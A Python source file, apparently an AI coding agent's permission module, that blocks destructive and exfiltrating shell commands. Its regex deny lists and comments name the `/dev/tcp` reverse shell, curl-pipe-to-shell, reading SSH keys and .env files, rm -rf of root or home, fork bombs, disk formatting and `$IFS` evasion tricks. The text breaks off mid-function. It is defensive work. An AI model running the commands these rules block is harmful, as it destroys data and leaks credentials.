"""Hardline denies: commands that are never allowed, in any mode.

Checked before any rule evaluation (and before modes: even ``yolo`` refuses
them). Extendable from config via ``permissions: {hardline: [...]}``.

The command line is first taken apart with a small quote-aware shell parser (:func:`parse`): simple commands are
split on ``&&  ||  ;  |  &  |&``, newlines and subshell parentheses, and everything nested inside them (``$(...)``,
backticks, ``bash -c "..."``, ``eval``, ``ssh host "..."``) is collected, so a denied command cannot hide behind a
lone ``&``, a quote or a substitution.
"""

from __future__ import annotations

import bisect
import os
import re
import shlex
from collections.abc import Callable, Iterator
from contextlib import contextmanager
from contextvars import ContextVar
from dataclasses import dataclass, field
from functools import cache, lru_cache
from urllib.parse import urlsplit

#: (name, regex) pairs matched against the raw command line and every simple command.
HARDLINE_PATTERNS: list[tuple[str, str]] = [
    # rm -rf / and ~ are caught by _rm_check (token based: any flag spelling, quotes, sudo/env wrappers)
    # env / printenv dumping the environment are caught by _env_dump_check (token based: it lets `env VAR=x cmd`,
    # `env -u X cmd` and `env -i cmd` fall through to the real command's checks, which a raw regex could not)
    ("mkfs", r"\b(?:mkfs(?:\.\w+)?|mke2fs|mke3fs|mkdosfs|mkntfs|mkreiserfs)\b"),  # mkfs / mkfs.ext4 / mke2fs ...
    ("dd-to-device", r"\bdd\b.*\bof=/dev/"),  # dd of=/dev/...
    # a function that pipes itself into itself in the background, however it is named (`:(){ :|:& }`, `f(){ f|f& }`)
    (
        "fork-bomb",
        r"(?:\b(\w+)\s*\(\)\s*\{\s*\1\s*\|\s*\1\s*&\s*\}"
        r"|\bfunction\s+(\w+)\s*(?:\(\))?\s*\{\s*\2\s*\|\s*\2\s*&\s*\}"
        r"|\b(\w+)\s*\(\)\s*\{\s*\3\s*&\s*\3\s*;?\s*\}"
        r"|:\s*\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\})",
    ),
    # bash's network redirects: the usual reverse shell (`bash -i >& /dev/tcp/HOST/PORT 0>&1`)
    ("dev-tcp", r"[<>]&?\s*/dev/(?:tcp|udp)/"),
    ("pipe-to-shell", r"\bcurl\b[^|]*\|\s*(?:sudo\s+)?(?:sh|bash)\b"),  # curl ... | sh
    ("wget-pipe-to-shell", r"\bwget\b[^|]*-O\s*-\s*[^|]*\|\s*(?:sudo\s+)?(?:sh|bash)\b"),
    # (?i): drvfs (/mnt/c) and macOS open ~/.ssh for ~/.SSH and .env for .ENV
    ("ssh-key-cat", r"(?i)\bcat\b[^\n;|&]*\.ssh/"),  # cat ~/.ssh/...
    # cat .env / *.env, but not the committed templates (.env.example ...)
    ("dotenv-cat", r"(?i)\bcat\b[^\n;|&]*\.env\b(?!\.(?:example|sample|template|dist)\b)"),
    # main/master as a whole ref (an operand, the end of a refspec, refs/heads/...), not inside a branch name such as
    # fix/main or main-docs
    (
        "git-push-force-main",
        r"\bgit\b[^\n;|&]*\bpush\b(?=[^\n;|&]*--force)"
        r"(?=[^\n;|&]*(?:[\s:+]|refs/heads/)(?i:main|master)(?![^\s;|&]))",
    ),
]

#: Remote hosts whose services must never be restarted from here. ``ssh <host> "<remote command>"`` can carry
#: ``&&``/``;`` inside the quotes, so these run on each *simple* command (quotes kept together), never on the raw
#: multi-command line, where ``.*`` would mix unrelated commands.
_REMOTE_HOSTS = ("protected-host-a", "protected-host-b")
_SSH_RESTART_PATTERNS = [
    (f"{host}-{what}-restart", rf"\bssh\b.*\b{host}\b.*\b{tool}\b.*\b(?:restart|stop|kill|down|rm)\b")
    for host in _REMOTE_HOSTS
    for what, tool in (("service", "systemctl"), ("docker", "docker"), ("compose", "docker-compose"))
]

#: A Windows drive target whose recursive deletion wipes the host (issue #169): a drive root (``C:``, ``C:\``, ``C:/``),
#: its ``Users`` tree (``C:\Users``, ``C:\Users\<name>``), the Windows directory (``C:\Windows``) or the installed
#: programs (``C:\Program Files``, ``C:\Program Files (x86)``, ``C:\ProgramData``), with ``/`` or ``\`` separators. A
#: string fragment (no flags), used inside the case-insensitive launcher patterns below; backslashes survive here
#: because these run on the raw simple command, before the posix tokenizer (which would eat them) ever sees it.
#: ``Program Files`` has a space in it, so it counts only where the quoted word (or the command) ends after it:
#: ``"C:\Program Files Custom"`` is another folder.
_WIN_DRIVE_DIR = (
    r"[A-Za-z]:(?:[\\/](?:users(?:[\\/][^\\/\s\"']+)?|windows|programdata"
    r"|program files(?: \(x86\))?(?=[\\/]?(?:\*(?:\.\*)?)?(?:[\"']|$))))?"
)
#: The user's profile (or the system drive or Windows directory) named through a variable: cmd's ``%USERPROFILE%``
#: (``%HOMEDRIVE%%HOMEPATH%``, ``%SystemDrive%``, ``%SystemRoot%``, ``%windir%``), PowerShell's ``$env:USERPROFILE``
#: (``${env:...}``) and ``$HOME``, and ``~``. It must start a word, so ``backup~`` is a file name, not the profile.
_WIN_VARS = r"(?:userprofile|homedrive|homepath|systemdrive|systemroot|windir)"
_WIN_PROFILE_VAR = (
    r"(?:(?<=[\s\"'=(,:])|^)"
    r"(?:(?:%" + _WIN_VARS + r"%)+|(?:\$\{?env:" + _WIN_VARS + r"\}?)+|\$\{?home\}?|~)"
)
#: A whole-tree target: one of the two above, then an optional separator and the ``*`` / ``*.*`` wildcard of everything
#: in it (``C:\*``, ``C:\*.*``, ``%USERPROFILE%\*``), then the end of the word (``(?=[\s"']|$)``). That end stops it at
#: the word's end, so a *deeper* path such as ``C:\Users\<name>\project`` or ``$env:USERPROFILE\proj\build`` -- an
#: ordinary project folder -- is NOT one of these.
_WIN_DRIVE = r"(?:" + _WIN_DRIVE_DIR + "|" + _WIN_PROFILE_VAR + r")[\\/]?(?:\*(?:\.\*)?)?(?=[\s\"']|$)"
#: PowerShell's ``-Recurse``: any unambiguous prefix of it (``-r``, ``-rec``, ``-Recurse``; Remove-Item has no other
#: parameter starting with r), starting a word, after a hyphen or the en/em dash PowerShell also accepts.
_PS_RECURSE = r"(?<![\w-])[-\u2013\u2014]r(?:e(?:c(?:u(?:r(?:s(?:e)?)?)?)?)?)?\b"
#: Remove-Item and the PowerShell aliases for it.
_PS_REMOVE = r"\b(?:remove-item|rm|ri|del|erase|rd|rmdir)\b"

#: A verb that is the command being run: at the start of the simple command, right after a launcher token
#: (``powershell Format-Volume``), or after a launcher's opening quote (``cmd /c "diskpart"``). Keeps the format/
#: diskpart rules below off prose and filenames. A string fragment used inside those case-insensitive patterns.
_WIN_CMD_POS = r"(?:^\s*|\b(?:cmd(?:\.exe)?|powershell|pwsh(?:\.exe)?)\b[^\"'\n]*[\s\"'])"

#: Windows / WSL destroyers, matched on each simple command (``cmd /c "..."`` and ``powershell -Command "..."`` keep
#: their quoted script in the sub, so the verb and target are visible). The recursive-delete rules fire only with a
#: launcher (or the verb starting the command) AND a recursive flag AND a whole-tree target from :data:`_WIN_DRIVE`,
#: in any order; ``rmdir /s /q build`` or ``Remove-Item -Recurse .\build`` has no such target, so a project subfolder
#: delete is never caught.
_WINDOWS_PATTERNS: list[tuple[str, str]] = [
    # cmd.exe /c|/k  del|erase .../s  or  rd|rmdir /s  on a drive root / \Users[\<name>] / \Windows / the programs
    (
        "win-cmd-recursive-delete",
        r"(?i)(?:\bcmd(?:\.exe)?\b(?=.*\s/[ck]\b)(?=.*\b(?:del|erase|rd|rmdir)\b)|^\s*(?:del|erase|rd|rmdir)\b)"
        r"(?=.*/s\b)(?=.*" + _WIN_DRIVE + ")",
    ),
    # powershell|pwsh (with -Command/-c or bare)  Remove-Item or an alias of it ... -Recurse  on those targets
    (
        "win-powershell-recursive-delete",
        r"(?i)(?:\b(?:powershell|pwsh)(?:\.exe)?\b(?=.*" + _PS_REMOVE + r")|^\s*remove-item\b)"
        r"(?=.*" + _PS_RECURSE + r")(?=.*" + _WIN_DRIVE + ")",
    ),
    # Format-Volume (PowerShell cmdlet), diskpart (partition tool) and the legacy `format X:` command only count as the
    # command being run, not as a word in prose or a filename (`cat notes-about-diskpart.md`, `echo "run diskpart"`):
    # _WIN_CMD_POS requires the verb to start the simple command, follow a launcher's quote (`cmd /c "diskpart ..."`),
    # or directly follow a launcher token (`powershell Format-Volume ...`).
    ("win-format-volume", r"(?i)" + _WIN_CMD_POS + r"format-volume\b"),
    ("win-format-drive", r"(?i)" + _WIN_CMD_POS + r"format\s+[A-Za-z]:[\\/]?(?=[\s\"']|$)"),
    ("win-diskpart", r"(?i)" + _WIN_CMD_POS + r"diskpart(?:\.exe)?\b"),
]
HARDLINE_SIMPLE_PATTERNS: list[tuple[str, str]] = [*_SSH_RESTART_PATTERNS, *_WINDOWS_PATTERNS]

#: Every hardline rule by name, for display (/permissions, the setup wizard): the regex ones, the token-based rm check
#: (see _rm_check) and the per-command ssh checks.
HARDLINE_NAMES: list[str] = [
    "rm-rf-root",
    "rm-rf-home",
    # read/grep/glob, or a bash argument, < source or glob that reads or sends keys, ~/.config/k3code,
    # /proc/*/environ, .env (engine.py: printing, testing, chmod, ssh -i and a copy destination are not reads;
    # rm, source, git add and --env-file ask a person)
    "sensitive-path",
    "fetch-and-run",  # a shell/interpreter running a $(...), `...` or <(...) that downloads (see _fetch_run_check)
    "download-and-run",  # a file an earlier command of the line downloaded, run by a later one (_download_run_check)
    "block-device-write",  # mkswap/wipefs/shred/parted... or a redirect/cp/tee onto a disk (see _block_device_check)
    "chmod-recursive-root",  # chmod/chown/chgrp -R on /, ~ or $HOME (also chown-, chgrp-recursive-root)
    "rsync-delete-root",  # rsync --delete into /, ~ or $HOME (see _destroy_check)
    "git-push-mirror",
    "git-push-delete-main",  # git push --delete/-d main, git push <remote> :main (see _git_push_check)
    "env-dump",  # env / printenv / export -p / set / declare -x printing the environment (see _env_dump_check)
    "scan-budget",  # a command too long to parse within the scan budget (see check)
    "too-large",  # a command too long to be read even by the raw-text scan (see oversize_check)
    "scan-depth",  # a command nested deeper than the parser follows (see check)
    "expansion-over-cap",  # a brace expansion too large to check word by word (see _check_expanded)
    *(n for n, _ in HARDLINE_PATTERNS),
    *(n for n, _ in HARDLINE_SIMPLE_PATTERNS),
]

_COMPILED: list[tuple[str, re.Pattern[str]]] = [(name, re.compile(rx)) for name, rx in HARDLINE_PATTERNS]
_COMPILED_SIMPLE: list[tuple[str, re.Pattern[str]]] = [(n, re.compile(r)) for n, r in HARDLINE_SIMPLE_PATTERNS]

#: Wrappers that run what follows (skipped when looking for the real command).
_WRAPPERS = frozenset(
    {
        "sudo",
        "doas",
        "env",
        "nohup",
        "time",
        "nice",
        "ionice",
        "command",
        "builtin",
        "exec",
        "timeout",
        "stdbuf",
        "setsid",
        "chrt",
    }
)
#: Windows interpreters reached from a WSL install through interop: ``powershell.exe``, ``cmd.exe``, ``pwsh``,
#: ``wsl.exe`` and the classic script hosts all run arbitrary code from their arguments, so they count as launchers
#: (never an ``always allow <prefix>`` rule) and the hardline looks inside what they are told to run. Matched after
#: lower-casing and dropping a Windows executable suffix, because drvfs (``/mnt/c``) is case-insensitive and interop
#: invokes ``foo.exe``: ``PowerShell.exe`` and ``/mnt/c/.../powershell.exe`` are the same program (issue #169).
WINDOWS_LAUNCHERS = frozenset(
    {
        "powershell",
        "pwsh",
        "cmd",
        "wsl",
        "wslg",
        "cscript",
        "wscript",
        "mshta",
        "rundll32",
        "regsvr32",
    }
)
#: How interop spells a Windows interpreter binary (``powershell.exe``); not script/data suffixes like ``.ps1``.
_WINDOWS_EXEC_SUFFIX = re.compile(r"\.(?:exe|com|bat)$")


def _windows_program(name: str) -> str:
    """``name`` (an argv0 basename) lower-cased and without a Windows executable suffix: ``PowerShell.EXE`` ->
    ``powershell``."""
    return _WINDOWS_EXEC_SUFFIX.sub("", name.lower())


def _windows_launcher(name: str) -> bool:
    """``name`` (an argv0 basename) is a Windows interpreter reached through WSL interop (see WINDOWS_LAUNCHERS)."""
    return _windows_program(name) in WINDOWS_LAUNCHERS


#: wsl.exe options that take a value; ``-e``/``--exec``/``--`` end its options.
_WSL_VALUE_OPTS = frozenset({"-d", "--distribution", "--distribution-id", "-u", "--user", "--cd", "--shell-type"})
#: PowerShell parameters that take a value (lower case, no leading ``-``): any prefix of one is the parameter, as
#: PowerShell accepts abbreviations (``-ExecutionPol``). Aliases that are no prefix are listed apart.
_PS_VALUE_PARAMS = (
    *("executionpolicy", "windowstyle", "version", "psconsolefile", "inputformat", "outputformat"),
    *("configurationname", "configurationfile", "settingsfile", "workingdirectory", "custompipename"),
)
_PS_VALUE_ALIASES = frozenset({"ep", "if", "of", "wd"})


def _windows_command_line(name: str, args: list[str]) -> list[str]:
    """The command line a Windows launcher runs from its arguments, joined as it joins them: ``wsl.exe [options]
    <command ...>`` (also after ``-e``/``--exec``/``--``), ``cmd.exe ... /c <command ...>`` (``/k``, ``/r``) and
    ``powershell.exe ... -Command <command ...>`` (any prefix of ``-Command``, or the first positional argument, which
    Windows PowerShell runs as the command). Read like the script of ``bash -c``, so the hardline sees an unquoted
    ``wsl.exe rm -rf ~`` or ``cmd.exe /c wsl rm -rf ~`` (issue #169). ``-File`` and ``-EncodedCommand`` give none."""
    prog = _windows_program(name)
    rest: list[str] = []
    if prog == "wsl":
        i = 1 if args[:1] == ["~"] else 0  # `wsl ~ ...` starts in the home directory
        while i < len(args) and args[i].startswith("-"):
            i += 1
            if args[i - 1] in ("-e", "--exec", "--"):
                break
            if args[i - 1] in _WSL_VALUE_OPTS:
                i += 1
        rest = args[i:]
    elif prog == "cmd":
        for i, a in enumerate(args):
            if a[:2].lower() in ("/c", "/k", "/r"):
                rest = [a[2:], *args[i + 1 :]] if a[2:] else args[i + 1 :]
                break
    elif prog in ("powershell", "pwsh"):
        i = 0
        while i < len(args):
            a = args[i]
            if a[:1] not in ("-", "/"):
                rest = args[i:]
                break
            word, colon, _ = a.lstrip("-/").lower().partition(":")
            if word and "command".startswith(word):
                rest = args[i + 1 :]
                break
            encoded = word in ("e", "ec") or (len(word) > 1 and "encodedcommand".startswith(word))
            if word and ("file".startswith(word) or encoded):
                break
            value = word in _PS_VALUE_ALIASES or any(p.startswith(word) for p in _PS_VALUE_PARAMS)
            i += 2 if word and value and not colon else 1
    return [" ".join(rest)] if rest else []


#: Commands that run arbitrary code from their arguments: an "always allow <prefix>" rule must never be offered for
#: them (one click on `python3 *` or `ssh *` would otherwise allow everything).
LAUNCHERS = frozenset(
    {
        "sh",
        "bash",
        "zsh",
        "dash",
        "ksh",
        "fish",
        "eval",
        "trap",
        "ssh",
        "xargs",
        "parallel",
        "su",
        "watch",
        "find",
        "python",
        "python3",
        "node",
        "perl",
        "ruby",
        "php",
        "lua",
        "awk",
        "gawk",
        "sed",
        "tee",
        "source",
        ".",
        *_WRAPPERS,
    }
)
#: Commands whose arguments name what runs (a package, a module, a script, a target, a container): a learned or
#: proposed ``<prefix> *`` rule (``uv *``, ``npx *``, ``docker run *``) would allow anything at all, so they are only
#: ever proposed as the exact command. Separate from LAUNCHERS, which also drives payload parsing.
WILDCARD_UNSAFE = frozenset(
    {"uv", "uvx", "npx", "bunx", "deno", "node", "perl", "ruby", "php", "sh", "bash", "zsh", "env", "xargs", "make"}
)
_WILDCARD_UNSAFE_PREFIXES = ("pip", "python")
_WILDCARD_UNSAFE_PAIRS = frozenset(
    {
        ("pnpm", "dlx"),
        ("pnpm", "exec"),
        ("bun", "x"),
        ("npm", "exec"),
        ("docker", "run"),
        ("docker", "exec"),
        ("podman", "run"),
        ("podman", "exec"),
        ("kubectl", "exec"),
    }
)


def _is_launcher_name(name: str) -> bool:
    """``name`` (an argv0 basename) runs code from its arguments: a POSIX launcher (LAUNCHERS) or a Windows
    interpreter reached through WSL interop (WINDOWS_LAUNCHERS)."""
    return name in LAUNCHERS or _windows_launcher(name)


def wildcard_unsafe(command: str) -> bool:
    """``command`` (or a rule pattern) starts with a command that must never get a ``<prefix> *`` rule (see
    WILDCARD_UNSAFE and WINDOWS_LAUNCHERS), including ``git -c key=value ...`` (a config value can name a program to
    run)."""
    toks = _tokens(command)
    while toks and _is_assignment(toks[0]):
        toks = toks[1:]
    if not toks:
        return False
    root = os.path.basename(toks[0])
    if root in WILDCARD_UNSAFE or root.startswith(_WILDCARD_UNSAFE_PREFIXES) or _windows_launcher(root):
        return True
    if root == "git":
        i = 1
        while i < len(toks) and toks[i].startswith("-"):
            if toks[i].startswith(("-c", "--config-env")):
                return True
            i += 2 if toks[i] in _GIT_VALUE_OPTS else 1
        return False
    operands = [t for t in toks[1:] if not t.startswith("-")]
    return bool(operands) and (root, operands[0]) in _WILDCARD_UNSAFE_PAIRS


_DANGEROUS_RM_TARGETS = frozenset(
    {
        "/",
        "/*",
        "~",
        "~/*",
        "$HOME",
        "${HOME}",
        "$HOME/*",
        "${HOME}/*",
        "/home",
        "/etc",
        "/usr",
        "/var",
        "/boot",
        "/bin",
        "/lib",
        "/lib64",
        "/sbin",
        "/root",
        "/opt",
        "/srv",
    }
)

#: Top-level folders of a Windows drive whose recursive delete wipes the host side (lower case, as drvfs folds case):
#: ``rm -rf`` of the drive, one of these or a profile below ``Users`` wipes the Windows host from inside WSL (issue
#: #169). A deeper path such as ``/mnt/c/Users/nils/project`` is a project folder and is left alone (see
#: windows_rm_target).
_WINDOWS_DRIVE_SUBDIRS = frozenset({"users", "windows", "program files", "program files (x86)", "programdata"})
#: The default WSL automount: a Windows drive is mounted at ``/mnt/<letter>``. A custom ``automount.root`` is read
#: from /proc/mounts instead (see :func:`k3code.permissions.engine.windows_drives`).
_DEFAULT_MNT_DRIVE = re.compile(r"^(/mnt/[a-z])(?:/|$)")


def _windows_drive_of(base: str, drives: list[str]) -> str | None:
    """The Windows drive root ``base`` (lower case) sits on or is: a drvfs mount from ``drives``, or the default
    ``/mnt/<letter>`` automount."""
    for d in drives:
        d = d.rstrip("/")
        if base == d or base.startswith(d + "/"):
            return d
    m = _DEFAULT_MNT_DRIVE.match(base)
    return m.group(1) if m else None


def windows_rm_target(base: str, drives: list[str]) -> bool:
    """``base`` (an expanded rm target, lower case, a trailing ``/*`` glob allowed) is a Windows drive root, a drive
    glob, one of its system folders (Users, Windows, ...) or a profile root ``<drive>/Users/<name>`` under one of the
    WSL ``drives`` or the default ``/mnt/<letter>``. Deleting any of these wipes the host side of a WSL install."""
    if base.endswith("/*"):
        base = base[:-2]
    drive = _windows_drive_of(base, drives)
    if drive is None:
        return False
    if base == drive:
        return True
    rest = base[len(drive) + 1 :].split("/")
    if len(rest) == 1 and rest[0] in _WINDOWS_DRIVE_SUBDIRS:
        return True
    return len(rest) == 2 and rest[0] == "users"  # a per-user profile root (its name is not known in advance)


def check(
    command: str, extra_patterns: list[str] | None = None, *, cwd: str | None = None, home: str | None = None
) -> str | None:
    """Return the hardline rule name if ``command`` is hardline-denied, else None.

    The regexes run on the cleaned command line (comments, line continuations and heredoc bodies removed) and on every
    simple command, its normalised argv (:func:`normalize_argv`) and everything nested inside it (``$(...)``,
    backticks, ``<(...)``, ``bash -c "..."``, ``eval``, ``ssh host "..."``, the substitutions of an unquoted heredoc
    body and the script a heredoc feeds to a shell). The structural checks (rm targets, git
    push, environment dumps, downloads fed to a shell) run on the normalised argv and the pipelines. ``cwd`` and
    ``home`` expand ``$PWD``, ``~`` and ``$HOME`` in rm targets (home defaults to the real one).
    """
    return check_parse(command, extra_patterns, cwd=cwd, home=home)[0]


def check_parse(
    command: str,
    extra_patterns: list[str] | None = None,
    *,
    cwd: str | None = None,
    home: str | None = None,
    oversize: Callable[[Parsed], bool] | None = None,
) -> tuple[str | None, Parsed]:
    """:func:`check` and the parse it read (``parse(command)``): the engine decides on that parse instead of parsing a
    long command line a second time. It looks up at most _TILDE_MAX_USERS ``~name`` users (see lookup_scope). A parse
    that ``oversize`` refuses is not checked (no hit): the caller refuses it as too large, without the checks' cost."""
    with lookup_scope():
        token = _PAYLOAD_STATE.set((0, cwd))  # the quoted-literal checks read their lines in this cwd
        try:
            return _check_parse(command, extra_patterns, cwd, home, oversize)
        finally:
            _PAYLOAD_STATE.reset(token)


#: Past this many characters a line is not read at all, not even by oversize_check: refused (``too-large``).
_MAX_SCAN_CHARS = 1_000_000


def oversize_check(command: str, cwd: str | None = None, home: str | None = None) -> str | None:
    """The hardline check of a line too large to check in full (the caller refuses it as too large if this finds
    nothing): only the raw-text scan reads it, in time linear in its length and within _RAW_SCAN_BUDGET, so a
    catastrophic run in it (``true; ... true; rm -rf ~``) is refused as on a small line; past that budget, or past
    _MAX_SCAN_CHARS, the line is refused too: the answer for a large line is never weaker than a hardline deny."""
    if len(command) > _MAX_SCAN_CHARS:
        return "too-large"
    home = home if home is not None else os.path.expanduser("~")
    text = _without_data_heredocs(command)
    return _raw_text_scan(text, [], _CODE_ARGV, _Dirs([cwd], cwd, home, []), home)


#: A heredoc operator's ``-`` and its delimiter word, quoted or not, ended where the shell ends a word (``<<'E'OF``,
#: whose delimiter is ``EOF``, is not read).
_OVERSIZE_HEREDOC = re.compile(r"<<(-?)[ \t]*(['\"]?)([\w.-]+)\2(?=[\s;&|<>()]|$)")
#: What the reading of _without_data_heredocs stops at outside quotes: a heredoc operator (not ``<<<``), a comment,
#: an arithmetic ``((``, ``$'``, ``$(``, a quote, an escape, a newline; inside double quotes and backticks.
_OVERSIZE_TOKEN = re.compile(r"(?<!<)<<(?!<)|(?:^|(?<=[\s;&|()]))#[^\n]*|\$?\(\(|\$'|\$\(|[\\'\"`\n]")
_OVERSIZE_DQUOTE = re.compile(r"[\\\"`]|\$\(")
_OVERSIZE_BQUOTE = re.compile(r"[\\`]")
#: What makes a heredoc's line more than one simple command: a pipe, a list, a substitution.
_OVERSIZE_COMPOUND = re.compile(r"[|;&`]|[$<>]\(")
#: Programs that write their heredoc body out as data, as on the normal path (no interpreter reads it as code); the
#: text programs (_raw_exempt) are data programs too.
_DATA_PROGRAMS = frozenset({"cat", "tee"})


def _data_heredoc_line(line: str, m: re.Match[str], line_start: int) -> bool:
    """The heredoc ``m`` on ``line`` (one simple command) feeds a quoted-delimiter body to ``cat``/``tee`` or a text
    program."""
    if not m.group(2) or line.count("<<") != 1 or _OVERSIZE_COMPOUND.search(line):
        return False
    head = line[: m.start() - line_start] + line[m.end() - line_start :]
    argv = _command_argv(_without_redirects(_tokens(head)))
    return bool(argv) and (os.path.basename(argv[0]) in _DATA_PROGRAMS or _raw_exempt([], argv))


def _without_data_heredocs(command: str) -> str:
    """``command`` without the bodies of the quoted-delimiter heredocs fed to a text program or ``cat``/``tee``
    (``cat > gen.sh <<'EOF'``) on a line that is one simple command: the normal path does not read those bodies as
    code, so the oversize scan does not either. The text is read once with its quotes, comments and escapes; an
    interpreter's body (``python3 - <<'EOF'``) is kept and skipped. Where the shell's reading of a body is uncertain
    the rest of the command is kept whole: an unquoted delimiter (``$((1<<2))`` reads as one too) or a ``<<-`` one
    (its end may be indented), a ``<<`` the pattern does not read, a second heredoc or an open quote or a
    continuation on its line, ``((``, ``$'...'`` and a substitution inside double quotes (their quotes nest)."""
    out: list[str] = []
    pos = i = top = 0  # top: where the last line that starts outside quotes and continuations starts
    quote = ""
    pending: re.Match[str] | None = None  # the heredoc operator on this line
    while True:
        if quote == "'":
            i = command.find("'", i) + 1
            if not i:
                break
            quote = ""
            continue
        t = (_OVERSIZE_DQUOTE if quote == '"' else _OVERSIZE_BQUOTE if quote else _OVERSIZE_TOKEN).search(command, i)
        if t is None:
            break
        tok, i = t.group(0), t.end()
        if tok == "\\":
            if pending and command.startswith("\n", i):
                break
            i += 1
            continue
        if quote:
            if tok != quote:
                break
            quote = ""
        elif tok in ("'", '"', "`"):
            quote = tok
        elif tok == "<<":
            pending = None if pending else _OVERSIZE_HEREDOC.match(command, t.start())
            if pending is None or pending.group(1) or not pending.group(2):
                break
            i = pending.end()
        elif tok == "\n":
            line_start, top = top, i
            if pending is None:
                continue
            m, pending, delim = pending, None, pending.group(3)
            if command.find("\n", m.end()) != i - 1:
                break  # a quote on the heredoc's line went on to the next line
            end = command.find("\n" + delim + "\n", i - 1)
            if end < 0 and command.endswith("\n" + delim) and len(command) - len(delim) >= i:
                end = len(command) - len(delim) - 1
            if end < 0:
                break
            if line_start == command.rfind("\n", 0, m.start()) + 1 and _data_heredoc_line(
                command[line_start : i - 1], m, line_start
            ):
                out.append(command[pos:i])
                pos = end + 1
            i = end + 1 + len(delim)
        elif not tok.startswith(("#", "$(")) or tok == "$((":
            break  # ``((``, ``$((``, ``$'``
    out.append(command[pos:])
    return "".join(out)


def _check_parse(
    command: str,
    extra_patterns: list[str] | None,
    cwd: str | None,
    home: str | None,
    oversize: Callable[[Parsed], bool] | None = None,
) -> tuple[str | None, Parsed]:
    home = home if home is not None else os.path.expanduser("~")
    budget = [_SCAN_BUDGET]
    parsed = parse(command, budget=budget)
    # past the scan budget a substitution's end is unresolved and the text after it was never read as commands, and
    # past the nesting the parser follows the commands in there were never read either: whatever runs there is
    # unknown, so the command is denied rather than allowed unchecked (yolo too). The checks below cannot lift that
    # deny and would tokenise every nesting level of such a command, so they are skipped.
    if budget[0] < 0 or parsed.too_deep:
        return ("scan-budget" if budget[0] < 0 else "scan-depth"), parsed
    if oversize is not None and oversize(parsed):
        return oversize_check(command, cwd, home), parsed
    _reserve_users(parsed.clean)
    dirs = _Dirs([cwd], cwd, home, _cdpath_entries(command))
    starts: dict[int, _Dirs] = {}  # per nested command (id of its parse): the directories it starts in
    try:
        hit = _match(parsed.clean, extra_patterns) or _check_parsed(parsed, extra_patterns, dirs, starts)
        if hit:
            return hit, parsed
        # the shell expands braces and splits `$IFS` after the words were read: `rm${IFS}-rf${IFS}/` and `{rm,-rf,/}`
        # run `rm -rf /`. The line and every nested command are checked once more in that form, and so are the
        # commands that form makes (`{bash,-c,'{rm,-rf,/}'}`), _EXPAND_MAX_DEPTH levels deep (see _check_expanded).
        hit = _check_expanded([parsed.clean, *parsed.nested], parsed, extra_patterns, cwd, home, budget, set(), 0)
        if hit:
            return hit, parsed
        # ... and each nested command whole, in the directories it starts in: `cd / && bash -c 'rm${IFS}-rf${IFS}*'`
        # runs `rm -rf *` in `/`, which the check above reads from the cwd
        hit = _check_nested_expanded(parsed, parsed, extra_patterns, budget, starts, 0)
        if hit:
            return hit, parsed
        return None, parsed
    except _TooDeep:  # a simple command that alternates wrappers and reserved words endlessly (see _command_argv)
        return "scan-depth", parsed


#: how many times a command the shell makes by expanding braces or splitting `$IFS` is itself expanded and checked;
#: one that still expands at the last level is denied (``scan-depth``)
_EXPAND_MAX_DEPTH = 3


def _check_expanded(
    texts: list[str],
    parsed: Parsed,
    extra: list[str] | None,
    cwd: str | None,
    home: str,
    budget: list[int],
    seen: set[str],
    depth: int,
) -> str | None:
    """Check ``texts`` (a line and its nested commands) in the form the shell runs them after brace expansion and
    `$IFS` splitting, then the nested commands that form has, ``depth`` levels down. Each expanded parse is added to
    ``parsed.expanded``. A brace expansion too large to read word by word is denied (``expansion-over-cap``): what it
    runs is unknown, so not even yolo allows it."""
    for text in texts:
        if text in seen:
            continue
        seen.add(text)
        try:
            alt = _expanded_text(text)
        except (_BraceOverCap, RecursionError):  # fail closed: a word too deep to expand is not checked
            parsed.expansion_over_cap = True
            return "expansion-over-cap"
        if alt is None or alt == text:
            continue
        if depth >= _EXPAND_MAX_DEPTH:
            return "scan-depth"
        alt_parsed = parse(alt, budget=budget)
        if budget[0] < 0 or alt_parsed.too_deep:
            return "scan-budget" if budget[0] < 0 else "scan-depth"
        _reserve_users(alt_parsed.clean)
        alt_dirs = _Dirs([cwd], cwd, home, _cdpath_entries(alt))
        hit = _match(alt_parsed.clean, extra) or _check_parsed(alt_parsed, extra, alt_dirs)
        if hit:
            return hit
        parsed.expanded.append(alt_parsed)
        hit = _check_expanded([alt_parsed.clean, *alt_parsed.nested], parsed, extra, cwd, home, budget, seen, depth + 1)
        if hit:
            return hit
    return None


def _check_nested_expanded(
    parsed: Parsed, root: Parsed, extra: list[str] | None, budget: list[int], starts: dict[int, _Dirs], depth: int
) -> str | None:
    """Check every nested command of ``parsed`` (a payload, a heredoc script) whole, brace-expanded and
    `$IFS`-split, in the directories it starts in (``starts``, recorded by _check_parsed): a ``cd`` before it or in it
    moves its relative targets. A command its expanded form nests is followed ``depth`` levels down, as in
    _check_expanded. Each expanded parse is added to ``root.expanded``."""
    for child in parsed.children:
        start = starts.get(id(child))
        if start is not None:
            try:
                alt = _expanded_text(child.clean)
            except (_BraceOverCap, RecursionError):  # fail closed, as in _check_expanded
                root.expansion_over_cap = True
                return "expansion-over-cap"
            if alt is not None and alt != child.clean:
                if depth >= _EXPAND_MAX_DEPTH:
                    return "scan-depth"
                alt_parsed = parse(alt, budget=budget)
                if budget[0] < 0 or alt_parsed.too_deep:
                    return "scan-budget" if budget[0] < 0 else "scan-depth"
                _reserve_users(alt_parsed.clean)
                hit = _match(alt_parsed.clean, extra) or _check_parsed(
                    alt_parsed, extra, start.spawn([start.where()]), starts
                )
                if hit:
                    return hit
                root.expanded.append(alt_parsed)
                hit = _check_nested_expanded(alt_parsed, root, extra, budget, starts, depth + 1)
                if hit:
                    return hit
        hit = _check_nested_expanded(child, root, extra, budget, starts, depth)
        if hit:
            return hit
    return None


def _check_parsed(
    parsed: Parsed, extra: list[str] | None, dirs: _Dirs, starts: dict[int, _Dirs] | None = None
) -> str | None:
    # relative rm/find targets are read in every directory the sub may run in, followed through the line (see _Dirs)
    home = dirs.home
    dirs.cond |= _conditional_names(parsed.clean)
    hit = _pipe_producer_scan(parsed.clean, dirs)
    if hit:
        return hit
    need = {k for ks in parsed.child_subs for k in ks}
    where: dict[int, _Where] = {}  # the directories of the subs a child came from, taken at that sub
    fetched: set[str] = set()  # files an earlier command of the line downloaded (see _download_run_check)
    for k, sub in enumerate(parsed.subs):
        if k in need:
            where[k] = dirs.where()
        words = _tokens(sub)
        argv = _command_argv(words)
        # `$(echo /)` in a delete or push target is `/`: the same checks on the line with those spelled out
